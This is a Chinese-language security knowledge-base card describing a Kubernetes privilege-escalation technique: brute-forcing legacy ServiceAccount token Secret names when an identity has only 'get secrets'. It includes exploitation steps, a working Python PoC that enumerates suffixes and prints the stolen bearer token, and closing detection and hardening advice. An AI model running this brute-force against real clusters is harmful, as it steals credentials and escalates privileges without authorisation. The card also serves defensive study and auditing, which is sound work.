---
id: cloud-k8s-rbac-get-secret-token-name-bruteforce
title: 仅有 get secrets 权限：按 ServiceAccount Token 命名规则爆破 Secret 名称
type: scenario
domain: cloud
path: cloud/k8s
technique: k8s-rbac-get-secret-sa-token-name-bruteforce
aliases:
- get secret 爆破
- SA token 名称爆破
- name-token-随机五位
- secrets get 无 list
- K8s Secret 名称枚举
tags:
- kubernetes
- rbac
- secret
- serviceaccount
- token
- bruteforce
- credential-theft
severity: high
confidence: medium
status: verified
cve: []
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V819
  verified_at: '2026-11-15T14:06:02+08:00'
  notes: 已对照原文核对：get 需知道对象名、Secret 名 <sa名>-token-<5位随机>、rand 字母表 bcdfghjklmnpqrstvwxz2456789（27 字符）、27^5=14,348,907 与原文及 rand.go 截图一致；dedup top 候选为 get/list secrets 直读与 create secrets 铸造 token，非重复。未验证点：原文仅给出候选 URL 生成脚本（PowerShell 截图），未展示完整爆破命中过程；卡片 PoC 为等价改写，未在真实集群复跑。
---

## 一句话结论

当身份只有 `get secrets` 而没有 `list secrets` 时，攻击者仍可利用旧版集群自动生成的 ServiceAccount Token Secret 命名规律做名称爆破：Secret 名为 `<sa名>-token-<5位随机>`，随机字符取自 27 个字符的固定字母表，最多 27^5≈1434 万种候选，逐个 `GET`，返回 200 即拿到该 SA 的令牌并切换身份。

## 原理

- RBAC 中 `get` 与 `list` 是不同 verb：`get` 必须知道对象名，`list` 才能枚举；管理员常只给业务身份 `get` 而忘记收回，导致“知道名字就能读”。
- 在 Kubernetes 1.24 之前的默认配置下，控制器为每个 ServiceAccount 自动创建一个 `kubernetes.io/service-account-token` 类型的 Secret，命名规则为 `sa.Name + "-token-" + rand.String(5)`。
- `rand.String` 使用的字母表为 `bcdfghjklmnpqrstvwxz2456789`：去掉元音以避免随机串拼出敏感词，共 27 个字符；后缀固定 5 位，故空间为 27^5=14,348,907。
- 攻击者通常已经知道 SA 名称（可 `get/list serviceaccounts`，或从 Pod spec、RoleBinding 中推断），于是可以枚举全部后缀，用 404/200 的差异确认命中。
- 命中后从 Secret 的 `data.token` 做 base64 解码即得到该 SA 的 Bearer Token；若该 SA 权限更高，就完成了以“只有 get”到“持有其 token”的提权。
- 该技巧依赖集群仍自动创建长期 token Secret；1.24+ 默认改为 TokenRequest 的 projected token，不再生成此类 Secret，攻击面显著减少。若 `get` 权限被 `resourceNames` 限定到具体名称，爆破也会被 RBAC 拦截。

## 触发条件

- 目标集群版本较旧（1.24 之前），或仍启用自动生成 SA token Secret 的行为。
- 当前身份对目标命名空间的 `secrets` 有 `get` 权限，但没有 `list`。
- 知道目标 ServiceAccount 名称，且命名空间内存在其自动生成的 token Secret。
- apiserver 允许较大量请求，且没有针对 404 激增的审计告警或速率限制。

## 利用步骤

1. 枚举 SA 名称：`kubectl get sa -n <ns>`，或从 Pod 的 `spec.serviceAccountName`、RoleBinding 的 subjects 中提取。
2. 选择要攻击的 SA，按 27 字符字母表生成 5 位后缀，拼成 `<sa名>-token-<后缀>`。
3. 并发对 `/api/v1/namespaces/<ns>/secrets/<候选名>` 发起 GET；404 表示不存在，200 表示命中。
4. 读取命中 Secret 的 `data.token`，base64 解码得到 Bearer Token。
5. 用该 token 重新枚举权限；若权限更高，继续 Secret 窃取、创建特权 Pod 等后续利用。

## PoC

```python
import itertools
import requests

ALPHABET = "bcdfghjklmnpqrstvwxz2456789"
BASE = "https://<apiserver>:6443/api/v1/namespaces/<ns>/secrets/"
HEADERS = {"Authorization": "Bearer <当前身份的 TOKEN>"}
SA = "bootstrap-signer"

for combo in itertools.product(ALPHABET, repeat=5):
    name = f"{SA}-token-{''.join(combo)}"
    r = requests.get(BASE + name, headers=HEADERS, verify=False, timeout=5)
    if r.status_code == 200:
        print("hit:", name)
        print(r.json()["data"]["token"])  # base64，解码后即为 Bearer Token
        break
```

生产环境应加并发与限速，并注意 403（被 resourceNames 限制）、401（token 失效）、429（限流）与 404 的区别。

## 变体与关联

- 变体：若还能 `get pods`，可直接从 Pod spec 读取 SA 名称，缩小目标范围。
- 变体：若 SA 名称本身也未知，可先通过 RoleBinding 的 subjects 或工作负载清单枚举。
- 现代替代路径：对 `serviceaccounts/token` 子资源有 create 权限时，可直接用 TokenRequest 为任意 SA 申请令牌，无需爆破（见关联卡）。
- 关联：[[cloud-k8s-k8s-rbac-secret-read]]（有 list 权限时无需爆破，直接枚举）、[[cloud-k8s-create-sa-token-secret-privesc]]（create secrets 权限铸造 token）、[[cloud-k8s-k8s-pod-sa-token-rbac-enumeration]]（前置权限枚举）。

## 检测与防御

- 检测：审计日志中同一身份在短时间内对同一命名空间产生大量 `secrets get` 404，随后出现 200，是典型的名称爆破特征；对 4xx 激增、单一前缀高频请求告警。
- 检测：关注对 `<sa名>-token-` 形式的固定模式请求；结合请求速率与来源 Pod/节点判断。
- 防御：不要给业务身份 `secrets` 的宽泛 `get`；必须给时用 `resourceNames` 精确限定，并同时禁用不必要的自动 token Secret。
- 防御：升级到 1.24+ 并关闭 legacy SA token 自动生成，改用有 audience/有效期的 projected token。
- 加固：启用 apiserver 审计与请求限流；对 Secret 访问设置告警；定期审计只给 get 不给 list 的 RBAC 规则。
